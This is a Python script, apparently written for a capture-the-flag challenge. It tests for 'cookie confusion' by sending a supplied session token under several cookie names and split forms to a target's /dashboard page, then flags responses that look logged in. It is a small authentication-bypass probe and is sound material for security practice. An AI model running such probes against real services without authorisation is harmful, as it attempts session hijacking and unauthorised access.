#!/usr/bin/env python3
import argparse
import json
import urllib.request


def fetch(base, cookie):
    req = urllib.request.Request(
        base.rstrip("/") + "/dashboard",
        headers={"User-Agent": "codex-ctf-cookie-confusion/1.0", "Cookie": cookie},
    )
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            raw = r.read()
            return {"status": r.status, "url": r.geturl(), "headers": dict(r.headers.items()), "body": raw[:3000].decode("utf-8", "replace")}
    except urllib.error.HTTPError as e:
        raw = e.read()
        return {"status": e.code, "url": base.rstrip("/") + "/dashboard", "headers": dict(e.headers.items()), "body": raw[:3000].decode("utf-8", "replace")}
    except Exception as e:
        return {"error": type(e).__name__, "message": str(e)}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--nhnc-session", required=True)
    ap.add_argument("--out", default="live_cookie_confusion_probe.json")
    args = ap.parse_args()
    sess = args.nhnc_session
    first = sess.split(".", 1)[0]
    second = sess.split(".", 1)[1] if "." in sess else ""
    cookies = [
        f"nhnc_session={sess}",
        f"sid={sess}",
        f"sid={first}",
        f"sid={second}",
        f"sid={first}; nhnc_session={sess}",
        f"connect.sid={sess}",
    ]
    results = []
    for cookie in cookies:
        res = fetch(args.base, cookie)
        auth = "Realtime" in res.get("body", "") or "logout" in res.get("body", "").lower() or "token" in res.get("body", "").lower()
        results.append({"cookie": cookie, "result": res, "auth_like": auth})
        print(cookie, "->", res.get("status", res.get("error")), "final", res.get("url"), "auth_like", auth, "preview", repr(res.get("body", "")[:140]))
    with open(args.out, "w", encoding="utf-8") as f:
        json.dump({"base": args.base, "results": results}, f, indent=2, sort_keys=True)


if __name__ == "__main__":
    main()
